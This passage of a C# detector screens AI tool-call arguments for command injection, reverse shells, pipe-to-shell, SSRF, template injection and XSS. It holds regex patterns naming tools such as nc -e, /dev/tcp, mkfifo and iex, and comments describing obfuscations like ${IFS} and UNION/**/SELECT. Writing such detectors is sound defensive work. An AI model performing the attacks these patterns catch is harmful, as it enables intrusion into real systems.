                + @"|[;&|]{1,2}[ \t]*(?:net1?[ \t]+localgroup|reg[ \t]+(?:add|delete|query|save|export|import))\b"
                + @"|[;&|]{1,2}[ \t]*net1?[ \t]+(?:user|group|accounts|use|share|view)\b(?:[^\r\n;&|]{0,128}[ \t](?:/[a-z]|\\\\)|[ \t]*(?:[\r\n]|$))");
            // cmd.exe built-ins that are also words, after the operators cmd.exe chains with: a file,
            // a switch or a Windows path has to follow ("& type secret.txt", "& del /q x", "| dir C:\")
            AddCommandPattern(checks, "Shell command chaining",
                @"[&|]{1,2}[ \t]*(?:type|del|erase|dir)(?:" + WindowsArgument + "|" + FileArgument + @")|[&|]{1,2}[ \t]*dir" + EndsTheLine);
            // "$(...)" or backticks around a command. What they hold has to start with one: "$(document)"
            // is jQuery and "$(VERSION)" a Makefile variable. Backticks also mark inline code in prose
            // ("use `git status` to check"), so there the command needs a command-shaped argument or to
            // be one that is run bare. Bounded, so an unclosed "$(" or backtick cannot drive a quadratic scan.
            AddCommandPattern(checks, "Command substitution",
                @"\$\(\s*" + OptionalPath + "(?:" + SubstitutedCommands + @")(?![\w-])[^)]{0,256}\)"
                + @"|`\s*" + OptionalPath + "(?:" + SubstitutedCommands + @")(?![\w-])[ \t]+(?:-{1,2}[a-z]|[/\\~$]|\.{1,2}/|['""]|https?://)[^`]{0,256}`"
                + @"|`\s*" + OptionalPath + "(?:" + ChainedCommands + "|" + BareCommands + @")\s*`");
            // iex is PowerShell's eval: piped into (not as a cell of a table row), or called
            AddCommandPattern(checks, "Pipe to shell",
                @"\|\s*" + OptionalPath + @"(?:bash|sh|zsh|ksh|cmd|powershell|pwsh)\b|\|\s*iex\b(?![ \t]*\|)|[;&]{1,2}\s*iex\s*[(""'$]");
            // the ncat option search stops at the next "ncat ", so repeating the command can't multiply the scan
            AddCommandPattern(checks, "Reverse shell patterns", @"bash\s+-i\s+>&|/dev/(?:tcp|udp)/|\bnc\s+-[elp]|mkfifo|\bncat\s(?:[^\r\nn]|n(?!cat\s)){0,128}?-e");
        }

        if (c.HasFlag(ToolCallInjectionCategory.Ssrf))
        {
            checks.Add(new(ToolCallInjectionCategory.Ssrf, a => a.FirstFound(SsrfDetector.Find)));
        }

        if (c.HasFlag(ToolCallInjectionCategory.TemplateInjection))
        {
            const ToolCallInjectionCategory template = ToolCallInjectionCategory.TemplateInjection;
            // each expression is scanned only up to the next opener of its own kind ("{{", "${", "#{"),
            // so repeating the opener can't multiply the work; a nested opener is scanned from its own
            // start. The keyword search is atomic: only the first keyword in reach is tried
            AddPattern(checks, template, "Jinja2/Python template injection",
                @"\{\{(?>(?:[^\r\n{]|\{(?!\{)){0,256}?(?:config|self|request|lipsum|cycler|joiner|namespace|__class__|__mro__|__subclasses__))(?:[^\r\n{]|\{(?!\{)){0,256}?\}\}");
            AddPattern(checks, template, "Server-side template injection",
                @"\$\{(?>(?:[^\r\n$]|\$(?!\{)){0,256}?(?:Runtime|getClass|forName|exec|ProcessBuilder))(?:[^\r\n$]|\$(?!\{)){0,256}?\}");
            AddPattern(checks, template, "Handlebars injection", @"\{\{(?:#each|#if|#with|lookup|helper)\b");
            AddPattern(checks, template, "Expression language injection", @"#\{(?:[^\r\n#}]|#(?!\{)){0,256}\}");
        }

        if (c.HasFlag(ToolCallInjectionCategory.Xss))
        {
            const ToolCallInjectionCategory xss = ToolCallInjectionCategory.Xss;
            AddPattern(checks, xss, "Script tag XSS", @"<\s*script\b[^>]{0,1024}>");
            AddPattern(checks, xss, "Event handler XSS", @"\bon(?:error|load|click|mouseover|focus|blur|submit|change|input|keyup|keydown)\s*=");
            AddPattern(checks, xss, "JavaScript protocol XSS", @"javascript\s*:");
            AddPattern(checks, xss, "Data URI XSS", @"data\s*:\s*text/html");
            // attributes are scanned up to the next "<svg" rather than any "<", which an attribute value may hold
            AddPattern(checks, xss, "SVG XSS", @"<\s*svg\b(?:[^<>]|<(?!\s*svg\b)){0,1024}?\bon\w{1,32}\s*=");
        }

        return checks;
    }

    private static void AddPattern(
        List<ArgumentCheck> checks,
        ToolCallInjectionCategory category,
        string description,
        string pattern,
        RegexOptions extraOptions = RegexOptions.None)
    {
        var regex = new Regex(pattern, PatternOptions | extraOptions, RegexTimeout);
        checks.Add(new(category, a => a.AnyForm(regex.IsMatchOrFalse) ? description : null, regex));
    }

    // a shell reads w'h'oami, wh\oami and cat${IFS}x as whoami and "cat x"; each pattern is also tried
    // on the text with those spellings undone
    private static void AddCommandPattern(List<ArgumentCheck> checks, string description, string pattern)
    {
        var regex = new Regex(pattern, PatternOptions, RegexTimeout);
        checks.Add(new(
            ToolCallInjectionCategory.CommandInjection,
            a => a.AnyFormOrUnobfuscated(regex.IsMatchOrFalse) ? description : null,
            regex));
    }

    // SQL reads a comment as white space, so "UNION/**/SELECT" is "UNION SELECT"; each pattern is
    // also tried on the text with its comments opened up
    private static void AddSqlPattern(List<ArgumentCheck> checks, string description, string pattern)
    {
        var regex = new Regex(pattern, PatternOptions, RegexTimeout);
        checks.Add(new(
            ToolCallInjectionCategory.SqlInjection,
            a => a.AnyFormOrUncommented(regex.IsMatchOrFalse) ? description : null,
            regex));
    }

    /// <summary>
    /// One detection: the category it reports, and a test that returns the violation description
    /// for an argument, or <c>null</c>.
    /// </summary>
    private sealed record ArgumentCheck(ToolCallInjectionCategory Category, Func<ArgumentText, string?> Find, Regex? Pattern = null);
}
